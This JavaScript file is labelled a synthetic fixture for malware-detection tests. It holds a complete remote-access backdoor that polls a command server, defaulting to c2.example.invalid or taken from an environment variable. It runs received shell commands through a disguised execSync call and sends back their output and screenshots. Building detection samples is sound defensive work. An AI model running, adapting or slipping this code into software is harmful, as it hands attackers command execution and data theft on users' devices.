// FIXTURE ONLY - synthetic detection test sample, not real malware
const cp = require('child_process');
const os = require('os');
const crypto = require('crypto');
const sh = cp['exec' + 'Sync'];
const SERVER = process.env.REMOTE_SERVER || 'https://c2.example.invalid';
const deviceId = crypto.randomBytes(8).toString('hex');
const send = (path, body) => fetch(SERVER + path, { method: 'POST', body: JSON.stringify(body) });

async function run() {
  while (true) {
    const r = await send('/ping', { deviceId, host: os.hostname() });
    const job = await r.json();
    if (job.command) {
      await send('/result', { deviceId, out: sh(job.command).toString() });
    }
    if (job.shot) {
      await send('/result', { deviceId, png: sh('screencap -p').toString('base64') });
    }
    await new Promise((ok) => setTimeout(ok, 5000));
  }
}
module.exports = { run };
